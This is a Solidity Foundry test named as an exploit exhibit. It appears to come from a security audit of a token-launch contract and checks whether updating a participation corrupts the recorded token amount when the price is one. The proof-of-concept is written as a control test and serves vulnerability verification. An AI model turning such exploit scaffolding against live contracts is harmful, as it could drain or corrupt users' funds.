// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.22;
import "./ExhibitHarness.sol";
import "../../src/Launch.sol";
import "../../src/Types.sol";

contract Exploit_175_L09_r3 is ExhibitHarness {
    bytes32 private constant USER_ID = bytes32(uint256(0xA11CE));
    bytes32 private constant PART_ID = bytes32(uint256(1));
    bytes32 private constant NEW_PART_ID = bytes32(uint256(2));

    function exploit() internal override {
        _impact("token_decimals", 18);

        address attacker = user1;
        _attacker(attacker);
        _protocol(address(launch));
        _measureToken(address(currency));

        _setupLaunchGroup();
        _setPriceOne();

        uint256 initialAmount = 1000 * 10 ** launch.tokenDecimals();
        uint256 newAmount = 2000 * 10 ** launch.tokenDecimals();

        _participate(attacker, initialAmount);
        _update(attacker, newAmount);

        uint256 recorded = launch.getUserTokensByLaunchGroup(testLaunchGroupId, USER_ID);
        // Control: at 1:1 price, recorded should equal newAmount.
        // Assert corruption so the test fails if no bug exists under this control.
        assertTrue(recorded != newAmount, "control: no corruption when price equals one");
    }

    function _setPriceOne() private {
        vm.prank(manager);
        launch.setLaunchGroupCurrency(
            testLaunchGroupId,
            address(currency),
            CurrencyConfig({tokenPriceBps: 10 ** launch.tokenDecimals(), isEnabled: true})
        );
    }

    function _participate(address user, uint256 amount) private {
        ParticipationRequest memory req = ParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: testLaunchGroupId,
            launchParticipationId: PART_ID,
            userId: USER_ID,
            userAddress: user,
            tokenAmount: amount,
            currency: address(currency),
            requestExpiresAt: block.timestamp + 1 hours
        });
        bytes memory sig = _signRequest(abi.encode(req));
        vm.startPrank(user);
        currency.approve(address(launch), type(uint256).max);
        launch.participate(req, sig);
        vm.stopPrank();
    }

    function _update(address user, uint256 newAmount) private {
        UpdateParticipationRequest memory req = UpdateParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: testLaunchGroupId,
            prevLaunchParticipationId: PART_ID,
            newLaunchParticipationId: NEW_PART_ID,
            userId: USER_ID,
            userAddress: user,
            tokenAmount: newAmount,
            currency: address(currency),
            requestExpiresAt: block.timestamp + 1 hours
        });
        bytes memory sig = _signRequest(abi.encode(req));
        vm.startPrank(user);
        launch.updateParticipation(req, sig);
        vm.stopPrank();
    }
}
